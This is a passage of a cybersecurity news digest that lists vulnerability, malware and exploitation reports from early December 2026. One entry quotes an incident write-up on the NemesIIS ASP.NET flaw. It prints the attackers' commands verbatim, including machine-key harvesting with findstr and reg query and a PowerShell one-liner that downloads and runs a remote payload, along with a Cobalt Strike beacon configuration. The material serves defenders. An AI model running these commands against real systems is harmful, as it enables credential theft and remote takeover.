- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 22. ['Dolos' AI Attack Hides Malicious Instructions Inside Images](https://www.darkreading.com/cyberattacks-data-breaches/dolos-ai-attack-malicious-instructions-images)

- Source: Dark Reading | Published: 2026-12-09T16:58:35.000Z | Severity: Monitor | Anchor: [#reporting-d061c1910498](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-d061c1910498) | Categories: AI Security
- Summary: The steganographic threat vector represents the next, obfuscated phase of prompt-injection-style attacks that can derail AI agents.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 23. [Windows IIS2Bleed flaw lets hackers steal ASP.NET keys, gain RCE](https://www.bleepingcomputer.com/news/security/windows-iis2bleed-flaw-lets-hackers-steal-aspnet-keys-gain-rce/)

- Source: Bleeping Computer | Published: 2026-12-09T15:52:58.000Z | Severity: Elevated | Anchor: [#reporting-c9e11de9164c](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-c9e11de9164c) | Categories: Vulnerability | CVEs: CVE-2026-145705
- Summary: A new vulnerability dubbed IIS2Bleed (CVE-2026-145705) in Microsoft Windows allows unauthenticated remote attackers to read server memory and steal sensitive data, potentially leading to remote code execution (RCE) under certain IIS/ASP.NET configurations…
- Earlier related coverage (30d): [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-145705)](https://sentryinsight.ricomanifesto.com/#cve-2026-145705), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 24. [Linux Bug Enables Sandbox Escape in Claude Cowork](https://www.darkreading.com/vulnerabilities-threats/linux-bug-sandbox-escape-claude-cowork)

- Source: Dark Reading | Published: 2026-12-09T15:41:45.000Z | Severity: Monitor | Anchor: [#reporting-fe2405863c50](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-fe2405863c50) | Categories: AI Security
- Summary: Your AI agent can be just as useful to an attacker as it is to you, allowing them to quietly run code on your machine while you're not looking.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 25. [What Social Engineering Attacks in 2026 Taught Us About Identity Security](https://www.bleepingcomputer.com/news/security/what-social-engineering-attacks-in-2026-taught-us-about-identity-security/)

- Source: Bleeping Computer | Published: 2026-12-09T15:01:11.000Z | Severity: Elevated | Anchor: [#reporting-b49bbd8aa9d8](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-b49bbd8aa9d8) | Categories: Identity
- Summary: Social engineering attacks in 2026 exposed weaknesses in employee identity verification, from IT support impersonation to fraudulent recruitment. Specops Software examines lessons from these attacks and how organizations can strengthen identity security across onboarding and account recovery…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 26. [26-Year-Old glibc Flaw Could Let Local Attackers Escalate Privileges on Ubuntu and Debian](https://thehackernews.com/2026/12/26-year-old-glibc-flaw-could-let-local.html)

- Source: The Hacker News | Published: 2026-12-09T14:54:01.000Z | Severity: Elevated | Anchor: [#reporting-180c455b0154](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-180c455b0154) | Categories: Vulnerability | CVEs: CVE-2026-136270
- Summary: A flaw in the GNU C Library (glibc) that has existed since November 2000 could allow a local attacker to gain elevated privileges through setuid programs, the library's maintainers disclosed yesterday. glibc ships with major Linux distributions, and fixed packages are already out for Ubuntu and Debian. Tracked as CVE-2026-136270 (CVSS score: 7.8), the issue affects glibc versions 2.2 through…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 27. [Introducing Wiz Vulnerability Intel Exchange, powered by OpenVEX](https://www.wiz.io/blog/wiz-openvex)

- Source: Wiz Research | Published: 2026-12-09T14:42:29.000Z | Severity: Elevated | Anchor: [#reporting-6c61c46ec761](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-6c61c46ec761) | Categories: Vulnerability
- Summary: Software vendors can now share which vulnerabilities actually affect their products, and Wiz applies that answer automatically across every mutual customer.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 28. [New TURNTAG Malware Alters Alarm and Safety Settings on Internet-Exposed Rockwell PLCs](https://thehackernews.com/2026/12/new-turntag-malware-alters-alarm-and.html)

- Source: The Hacker News | Published: 2026-12-09T14:27:04.000Z | Severity: Elevated | Anchor: [#reporting-6796bc275394](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-6796bc275394) | Categories: Malware
- Summary: Cybersecurity researchers have disclosed details of the tenth Industrial Control Systems (ICS)-focused malware that has been used to target internet-exposed Rockwell Automation programmable logic controllers (PLCs) at water, wastewater, oil and gas, and manufacturing sites at scale. The malware has been codenamed TURNTAG by Dragos, which attributed the artifact to a threat group it calls…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 29. [Drupal Webshell Attack Builds a Microsoft 365 Phishing Page](https://www.huntress.com/blog/drupal-webshell-attack)

- Source: Huntress | Published: 2026-12-09T14:00:00.000Z | Severity: Elevated | Anchor: [#reporting-36195e8de2e5](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-36195e8de2e5) | Categories: Identity
- Summary: Drupal admin login led to a fake module, a webshell, and a Microsoft 365 AiTM phishing page on the victim's own site. See the chain and how to stop it.
- Earlier related coverage (30d): [Drupal warns of new site takeover flaw exploited in attacks](https://sentrydigest.ricomanifesto.com/archive/2026-11-27/#reporting-319bafb516c2) (12d earlier, 2026-11-27, related: Drupal); [Drupal Patches Critical Installer Flaw That Could Give Unauthenticated Attackers Control of Sites](https://sentrydigest.ricomanifesto.com/archive/2026-11-19/#reporting-88c544823e0d) (20d earlier, 2026-11-19, related: Drupal); [Drupal Warns of New Highly Critical Site Takeover Vulnerability Under Active Exploitation](https://sentrydigest.ricomanifesto.com/archive/2026-11-26/#reporting-61e3be14c2b6) (13d earlier, 2026-11-26, related: Drupal)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 30. [Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748)

- Source: Field Effect | Published: 2026-12-09T13:46:31.000Z | Severity: Elevated | Anchor: [#reporting-84d3dd553416](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-84d3dd553416) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: Update 6 - Dec. 10, 2026 @ 06:00 UTC: Field Effect has now observed threat actors attempting to deploy web shells on IIS servers compromised through NemesIIS. After identifying the web root from the IIS configuration, a threat actor used certutil.exe to decode a Base64-encoded file into a randomly named .aspx page capable of executing commands submitted through HTTP requests. A long-standing Field Effect endpoint policy blocked the decode, so the web shell was not written. On servers without a similar control, the page would give the threat actor a separate way to run commands that does not depend on the vulnerability and remains in place after CVE-2026-142748 is patched.
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 31. [Researchers Chain Four gVisor Flaws to Escape Container Sandbox and Gain Host Root](https://thehackernews.com/2026/12/researchers-chain-four-gvisor-flaws-to.html)

- Source: The Hacker News | Published: 2026-12-09T12:40:00.000Z | Severity: Elevated | Anchor: [#reporting-e0e092095812](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-e0e092095812) | Categories: Cloud, Vulnerability
- Summary: Four vulnerabilities in gVisor, the open-source sandbox created by Google to run untrusted code, let a malicious container image break out and run code as root on the host machine, researchers at the vulnerability discovery platform Xint said yesterday. The escape worked in gVisor's default configuration, and the last fix was shipped last week. Operators who run untrusted containers on gVisor…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 32. [CISA Adds Six Known Exploited Vulnerabilities to Catalog](https://www.cisa.gov/news-events/alerts/2026/12/09/cisa-adds-six-known-exploited-vulnerabilities-catalog)

- Source: CISA Cybersecurity Advisories | Published: 2026-12-09T12:00:00.000Z | Severity: Critical | Anchor: [#reporting-c7da010ead1f](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-c7da010ead1f) | Categories: AI Security, Exploitation, Vulnerability | CVEs: CVE-2026-23871, CVE-2026-52910, CVE-2026-131530, CVE-2026-142748, CVE-2026-144435, CVE-2026-145717
- Summary: CISA has added six new vulnerabilities to its Known Exploited Vulnerabilities (KEV) Catalog, based on evidence of active exploitation. CVE-2026-23871 Meta Platforms WhatsApp Improper Input Validation Vulnerability CVE-2026-52910 Linux Kernel BPF Reuseport Race Condition Vulnerability CVE-2026-131530 Cisco Secure Email Gateway Improper Neutralization of Directives in Dynamically Evaluated Code Vulnerability CVE-2026-142748 Microsoft .NET Framework Code Injection Vulnerability CVE-2026-144435 F5 AI Guardrails and Red Team Server-Side Request Forgery Vulnerability CVE-2026-145717 F5 BIG-IP APM Improper Neutralization of Directives in Dynamically Evaluated Code ('Eval Injection') Vulnerability These types of vulnerabilities are a frequent attack vector for malicious cyber actors and pose significant risks to the federal enterprise. Binding Operational Directive (BOD) 26-04: Prioritizing Security Updates Based on Risk establishes vulnerability management requirements for Federal Civilian Executive Branch (FCEB) agencies. BOD 26-04 reinforces the importance of the KEV Catalog and requires federal agencies to prioritize rapid remediation of high-risk vulnerabilities, specifically those identified by Common Vulnerabilities and Exposures (CVEs) listed in CISA’s KEV Catalog on publicly exposed assets that grant total control of the asset post-exploitation, while deferring action for lower-risk vulnerabilities. BOD 26-04 further establishes basic expectations for when agencies must check whether threat actors compromised the system before the patch was applied. While BOD 26-04 applies only to FCEB agencies, CISA encourages all organizations to adopt risk-based vulnerability management and prioritize remediation of KEV Catalog vulnerabilities. CISA will continue to add vulnerabilities to the catalog that meet the specified criteria. Aware of an exploited vulnerability not currently listed in the KEV Catalog? Submit it for potential addition through CISA’s KEV Nomination Form. Potential KEV additions must have a CVE ID, evidence of exploitation, and clear mitigation guidance.
- Earlier related coverage (30d): [WhatsApp Patches 3 Security Flaws, Including Android Bug Suspected of Use in Scams](https://sentrydigest.ricomanifesto.com/archive/2026-11-20/#reporting-b44c0a854e15) (19d earlier, 2026-11-20, same CVE: CVE-2026-23871); [F5 Warns 6 Critical BIG-IP Flaws Can Crash Traffic in Specific Setups, May Allow RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-18/#reporting-4ab4f5e03685) (21d earlier, 2026-11-18, related: APM, BIG-IP, F5); [F5 releases emergency patches for critical BIG-IP RCE flaws](https://sentrydigest.ricomanifesto.com/archive/2026-11-20/#reporting-6008bba5a127) (19d earlier, 2026-11-20, related: BIG-IP, F5)
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 33. [Microsoft resolves SQL Server issues caused by Windows updates](https://www.bleepingcomputer.com/news/microsoft/microsoft-resolves-sql-server-issues-caused-by-windows-updates/)

- Source: Bleeping Computer | Published: 2026-12-09T11:56:28.000Z | Severity: Elevated | Anchor: [#reporting-2ac9dec25972](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-2ac9dec25972) | Categories: Vulnerability
- Summary: Microsoft has fixed a known issue that triggers SQL Server performance and stability problems after installing Windows updates released since the October 2026 Patch Tuesday…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 34. [NemesIIS - Critical ASP.NET Remote Code Execution Vulnerability (CVE-2026-142748): Everything you need to know](https://www.wiz.io/blog/cve-2026-142748-asp-net-framework-remote-code-execution-vulnerability)

- Source: Wiz Research | Published: 2026-12-09T11:55:05.000Z | Severity: Elevated | Anchor: [#reporting-3c88ca6b0cb3](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-3c88ca6b0cb3) | Categories: Vulnerability | CVEs: CVE-2026-142748
- Summary: Detect and mitigate NemesIIS (CVE-2026-142748): A remote code execution vulnerability in Microsoft .NET Framework runtime compilation.
- Earlier related coverage (30d): [Microsoft Closes 2026 With 1,300+ Patch Tuesday Fixes](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-466f8486f418) (1d earlier, 2026-12-09, related: NET, NemesIIS); [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 35. [The Top 5 Predictions for AI Penetration Testing in 2027](https://thehackernews.com/2026/12/the-top-5-predictions-for-ai.html)

- Source: The Hacker News | Published: 2026-12-09T11:30:00.000Z | Severity: Elevated | Anchor: [#reporting-bfb90c4e807a](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-bfb90c4e807a) | Categories: AI Security, Exploitation
- Summary: For most of the past decade, enterprises could treat penetration testing as an annual checkpoint because their infrastructure changed slowly enough for a once-a-year snapshot to stay roughly accurate. That is no longer true. As the gap between discovery and exploitation narrows to three days or less, that mismatch shows why security teams need greater validation capabilities and continual…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 36. [Critical ASP.NET NemesIIS Flaw Draws Exploitation Attempts Just Hours After Disclosure](https://thehackernews.com/2026/12/critical-aspnet-nemesiis-flaw-draws.html)

- Source: The Hacker News | Published: 2026-12-09T11:26:24.000Z | Severity: Critical | Anchor: [#reporting-39733d752a9c](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-39733d752a9c) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: A newly patched critical security flaw impacting classic ASP.NET is already witnessing active exploitation efforts in the wild, less than 24 hours of public disclosure. The vulnerability in question is CVE-2026-142748 (CVSS score: 9.8), a case of unauthenticated remote code execution affecting Microsoft Internet Information Services (IIS) servers that have ASP.NET enabled. .NET 5+ and .NET Core…
- Earlier related coverage (30d): [Microsoft Closes 2026 With 1,300+ Patch Tuesday Fixes](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-466f8486f418) (1d earlier, 2026-12-09, related: NET, NemesIIS); [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 37. [Hackers Poison WordPress Plugin Notification Feeds to Plant Hidden Admin Accounts](https://thehackernews.com/2026/12/hackers-poison-wordpress-plugin.html)

- Source: The Hacker News | Published: 2026-12-09T11:07:42.000Z | Severity: Elevated | Anchor: [#reporting-73e283f9ebc9](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-73e283f9ebc9) | Categories: Supply Chain
- Summary: Cybersecurity researchers have disclosed details of a software supply chain attack targeting the ExtendThemes ecosystem by poisoning the notification feeds associated with eight WordPress plugins to run malicious JavaScript and create rogue administrator accounts. "The attackers did not modify plugin source code on WordPress.org. Instead, the threat actors poisoned the remote notification feeds…
- Earlier related coverage (30d): [ExtendThemes supply chain attack creates rogue WordPress admins](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-67eacec2ed8a) (1d earlier, 2026-12-09, related: ExtendThemes, JavaScript, WordPress); [WordPress Blocks Six Backdoored WP Connect Plugins Before Malicious Releases Go Live](https://sentrydigest.ricomanifesto.com/archive/2026-11-25/#reporting-da78c9293f40) (14d earlier, 2026-11-25, related: WordPress); [Hackers exploit critical WordPress WP Rocket flaw to breach sites](https://sentrydigest.ricomanifesto.com/archive/2026-11-30/#reporting-06e868b9b248) (9d earlier, 2026-11-30, related: WordPress)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 38. [Emperador ransomware uses new SystemKiller tool to disable security](https://www.bleepingcomputer.com/news/security/emperador-ransomware-uses-new-systemkiller-tool-to-disable-security/)

- Source: Bleeping Computer | Published: 2026-12-09T11:00:00.000Z | Severity: Critical | Anchor: [#reporting-e8f6b91cd577](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-e8f6b91cd577) | Categories: Ransomware
- Summary: A relatively new ransomware group called Emperador is using a Microsoft-signed, custom tool called SystemKiller that can disable security products from 30 vendors before encrypting files…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 39. [Ivanti warns of max-severity ITSM remote code execution flaw](https://www.bleepingcomputer.com/news/security/ivanti-warns-of-max-severity-itsm-remote-code-execution-flaw/)

- Source: Bleeping Computer | Published: 2026-12-09T10:50:25.000Z | Severity: Elevated | Anchor: [#reporting-ce10220cd058](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-ce10220cd058) | Categories: Exploitation, Vulnerability
- Summary: ​Ivanti has patched a maximum-severity flaw in its IT Service Management (ITSM) platforms that can be exploited to gain remote code execution on unpatched systems…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 40. [NemesIIS (CVE-2026-142748): Critical Unauthenticated Remote Code Execution In Microsoft .NET Framework](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework)

- Source: Rapid7 | Published: 2026-12-09T10:44:57.000Z | Severity: Elevated | Anchor: [#reporting-5ce71165dfb0](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-5ce71165dfb0) | Categories: Cloud, Exploitation, Identity, Vulnerability | CVEs: CVE-2026-142748
- Summary: Overview On December 8, 2026, Microsoft published a security advisory for CVE-2026-142748, a critical code injection vulnerability affecting ASP.NET on Microsoft .NET Framework. The vulnerability, dubbed NemesIIS, has a CVSSv3.1 score of 9.8 and is classified as improper control of generation of code (CWE-94). An unauthenticated attacker can send a specially crafted HTTP request to an affected application that uses ASP.NET runtime compilation, and execute code with the permissions of the web application, without user interaction. CVE-2026-142748 was added to CISA KEV on December 9, 2026. The issue is in the ASP.NET runtime compilation pipeline rather than a specific application. Microsoft notes that third-party applications and frameworks that use this pipeline may also be affected. Microsoft's CVE FAQ states that .NET 5+ and .NET Core are not affected. Searchlight Cyber separately identifies ASP.NET Core as outside the vulnerability's scope. Microsoft's December 8 advisory states that exploitation had not been detected at the time of publication, but assesses future exploitation as more likely. On December 9, GreyNoise reported in-the-wild exploitation, while Previdian and watchTowr reported exploitation attempts. Searchlight Cyber released its full technical analysis after GreyNoise's observation and VulnCheck's publication of proof-of-concept (PoC) material. According to Microsoft, specially crafted characters in a request path can escape compiler directives in source generated during ASP.NET dynamic compilation, enabling unauthenticated remote code execution against vulnerable systems. Given the critical severity, unauthenticated network attack vector, public technical details, and reported exploitation, Rapid7 recommends applying Microsoft’s security updates on an emergency basis, outside of normal patch cycles, and investigating affected internet-facing systems for signs of compromise. On December 9, Rapid7 Intelligence’s Christiaan Beek and Douglas McKee went live to discuss the vulnerability, share what they’ve seen in customer environments, and offer actionable next steps. Watch the replay on LinkedIn here. Rapid7 observed exploitation At all impacted customers, Rapid7 observed the execution of enumeration commands to confirmation exploitation: cmd /c whoami&echo RCE:&set /a <8 digits>-1 cmd /c echo NEMESIIS-RCE:-$&whoami Rapid7 observed the threat actors target machine keys on the impacted servers to establish persistence after a patch. Rapid7 observed activity after the execution of the original enumeration commands wherein a request was sent to the target endpoint which was responsible for the enumeration and collection of ASP.NET machine keys, see sample command line below: C:\Windows\System32\cmd.exe /c (echo NEMESIIStzfn900&findstr /s /i /c:machineKey C:\WINDOWS\Microsoft.NET\Framework64\v4.0.30319\Config\*.config&echo NEMESIIStzfn901&findstr /s /i /c:machineKey C:\WINDOWS\Microsoft.NET\Framework\v4.0.30319\Config\*.config&echo NEMESIIStzfn902&whoami /user&echo NEMESIIStzfn903® query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s) > C:\WINDOWS\TEMP\o_yvsho6.txt 2>&1 The output file was retrieved and confirmed to hold data such as the SID of the compromised entity, along with the full AutoGenKeyV4 Machine key, which could be used for further exploitation/persistence within the target network. findstr /s /i /c:machineKey C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\*.config reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s C:\Windows\TEMP\o_<6 chars>.txt Cobalt Strike deployment In some environments, Rapid7 observed the threat actor execute PowerShell to initiate a connection to a remote server: (IEX ((new-object net.webclient).downloadstring('hxxp[://]38.33.137.165:30858/Wmdrb')) Rapid7 acquired the script and observed an obfuscated loader which is designed to execute a second stage PowerShell script in memory. Rapid7 acquired the second stage payload and determined it to be a shellcode runner - responsible for injecting a Cobalt Strike beacon into the following processes: spawnto_x86 - '%windir%\\syswow64\\svchost.exe -k wksvc' pawnto_x64 - '%windir%\\sysnative\\werfault.exe' Rapid7 determined this specific beacon communicates via POST requests to the Command and Control (C2) server: 38[.]33[.1]37[.]165/Swagger/Define/ver2/v4.01/cloud/XLNZ7 and GET requests to 38[.]33[.1]37[.]165/Swagger/Display/ver2/v9.26/cloud/2A8GE using the user agent Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6. The full beacon configuration is available in the Indicators of Compromise (IOC) section of this blog post. Affected products Microsoft’s affected-product matrix includes the following .NET Framework branches, depending on the underlying Windows release: Microsoft .NET Framework 3.5 Microsoft .NET Framework 4.6.2, 4.7, 4.7.1, and 4.7.2 Microsoft .NET Framework 4.8 Microsoft .NET Framework 4.8.1 The supported operating systems listed by Microsoft include Windows 10 versions 1607, 1809, 21H2, and 22H2; Windows 11 versions 23H2, 24H2, 25H2, 26H1, and 26H2; and Windows Server 2016, 2019, 2022, and 2025. An affected .NET Framework version alone does not establish remote reachability; the application must use ASP.NET runtime compilation. Mitigation guidance Microsoft released security updates for CVE-2026-142748 on December 8. Organizations should install the applicable .NET Framework security update on affected Windows and Windows Server systems, then restart those systems. Organizations using third-party ASP.NET-based applications should also obtain an application version that includes the security fix where the vendor supplies one. The applicable update depends on the exact Windows release and installed .NET Framework combination. The following table summarizes Microsoft’s Windows Server update matrix: Windows Server release .NET Framework versions Security update Fixed builds Windows Server 2016 3.5 and 4.6.2/4.7/4.7.1/4.7.2 KB5134786 2.0.50727.8990 and 4.7.4152.0 Windows Server 2016 4.8 KB5137295 4.8.4813.0 Windows Server 2019 3.5 and 4.6.2/4.7/4.7.1/4.7.2 KB5137290 2.0.50727.9077 and 4.7.4152.0 Windows Server 2019 3.5 and 4.8 KB5137289 2.0.50727.9077 and 4.8.4813.0 Windows Server 2022 3.5 and 4.8 KB5137287 2.0.50727.9192 and 4.8.4813.0 Windows Server 2022 3.5 and 4.8.1 KB5137284 2.0.50727.9192 and 4.8.9366.0 Windows Server 2025 3.5 and 4.8.1 KB5137282 2.0.50727.9192 and 4.8.9366.0 Organizations should use Microsoft’s advisory to select updates for Windows client systems and any other affected combinations. Organizations unable to patch immediately should configure the custom rules in Microsoft’s Azure Web Application Firewall guidance for their Azure Front Door, Azure Application Gateway, or Application Gateway for Containers deployment. Select the instructions matching the service and ruleset version. These rules target known exploitation patterns and provide supplementary protection while security updates are deployed; they are not a substitute for patching. For the latest affected-product matrix, security updates, and remediation guidance, refer to Microsoft’s security advisory. Rapid7 customers Exposure Command, Vulnerability Management, and Nexpose Exposure Command, Vulnerability Management, and Nexpose customers can assess exposure to CVE-2026-142748 with authenticated vulnerability checks available in the December 8, 2026 content release. Intelligence Hub Customers leveraging Rapid7’s Intelligence Hub can access Suricata and Sigma detection rules for CVE-2026-142748. InsightIDR and Managed Detection and Response InsightIDR and Managed Detection and Response customers have existing detection coverage through Rapid7's expansive library of detection rules. Rapid7 recommends installing the Insight Agent on all applicable hosts to ensure visibility into suspicious processes and proper detection coverage. The following detection rules are deployed and alerting on activity related to exploitation: Webshell - Discovery and User Enumeration Webshell - Commands Launched by Webserver Webshell - IIS Spawns CMD For Reconnaissance Indicators of compromise IP addresses Threat actor source IP addresses: 38.107.226[.]234 23.166.88[.]228 68.168.29[.]23 67.220.7[.]79 23.166.88[.]28 38.114.120[.]119 38.91.106[.]108 38.75.137[.]171 68.168.29[.]21 23.166.88[.]129 169.197.142[.]15 67.220.73[.]34 38.143.66[.]60 67.220.85[.]202 68.164.5[.]119 38.91.107.[.]112 Cobalt Strike beacon C2: 38.33.137[.]165 Cobalt Strike config Beacon Version: Cobalt Strike 4.4 Payload Type: windows-beacon_http-reverse_http License ID: 987654321 [C2 & Network] Server: 38.33.137[.]165 Port: 21053 GET URI: /Swagger/Display/ver2/v9.26/cloud/2A8GE POST URI: /Swagger/Define/ver2/v4.01/cloud/XLNZ7 User-Agent: Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6 Sleep / Jitter: 3000ms (18% jitter) Max Get Size: 16777854 Proxy Type: 2 (IE settings) [HTTP Traffic Artifacts] GET Headers: Accept: application/xhtml+xml, image/*, application/xml Accept-Language: sv-fi Accept-Encoding: gzip, * Cookie: 8VN_9UCLRGUJLNXY5V9DBPGQ9GRK18AKHEBY= POST Headers: Accept: application/json, application/xhtml+xml, application/xml Accept-Language: it Accept-Encoding: identity, br POST Parameter: _SAGVRQVD= [Host & Injection Behavior] SpawnTo (x64): %windir%\sysnative\werfault.exe SpawnTo (x86): %windir%\syswow64\svchost.exe -k wksvc Inject Perms: PAGE_READWRITE (initial) -> PAGE_EXECUTE_READ (final) Inject Method: NtMapViewOfSection + RtlUserThreadStart / LoadLibraryA Stage Cleanup: Enabled (bStageCleanup = 1) File hashes Wmdrb Sha256: 49802358d111c1e28a9919f50cc3e42f146381ec27bf3135c32035866ff3f377 Sha1: 184c24db0ae29cc0411c4e69675a94f40c16c224 MD5: 46c4c75c8187157b3ba1fdfa649a0ed0 Updates December 9, 2026: Initial publication. December 9, 2026: Added Intelligence Hub coverage. December 9, 2026: Added the Rapid7 observed exploitation and Indicators of compromise section, added InsightIDR and Managed Detection and Response coverage. December 9, 2026: Updated Overview section to reflect CVE addition to CISA KEV.
- Earlier related coverage (30d): [Patch Tuesday - December 2026](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-3e52e58bd0f5) (1d earlier, 2026-12-09, related: 24H2, Azure, NET); [Microsoft Closes 2026 With 1,300+ Patch Tuesday Fixes](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-466f8486f418) (1d earlier, 2026-12-09, related: NET, NemesIIS); [Fortra Revokes All Current Cobalt Strike License Keys After Reported AI-Driven Cyberattack](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-d49cc446e1bf) (1d earlier, 2026-12-09, related: Cobalt, Strike)
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 41. [Microsoft fixes boot issues caused by recent Windows updates](https://www.bleepingcomputer.com/news/microsoft/microsoft-fixes-boot-issues-caused-by-recent-windows-updates/)

- Source: Bleeping Computer | Published: 2026-12-09T09:44:22.000Z | Severity: Monitor | Anchor: [#reporting-54eb9a245505](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-54eb9a245505)
- Summary: Microsoft has resolved a known issue that caused boot problems on systems with outdated PxHlpa64.sys drivers after installing Windows 11 updates released since October 2026…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 42. [December 2026 Patch Tuesday: 1,329 Flaws, Exchange Zero-Day Still Open](https://socradar.io/blog/december-2026-patch-tuesday/)

- Source: SOCRadar | Published: 2026-12-09T09:24:52.000Z | Severity: Critical | Anchor: [#reporting-a5cac4510afd](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-a5cac4510afd) | Categories: Cloud, Vulnerability
- Summary: Microsoft’s December 2026 Patch Tuesday, released on December 8, fixes 1,329 vulnerabilities across Windows, Office, SQL Server, Exchange Server, SharePoint, .NET, Azure services and developer tools. The count sits below October’s record of 1,413 but above November’s 1,094, which keeps Microsoft’s monthly totals above 1,000 for a third month in a row. The release includes…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

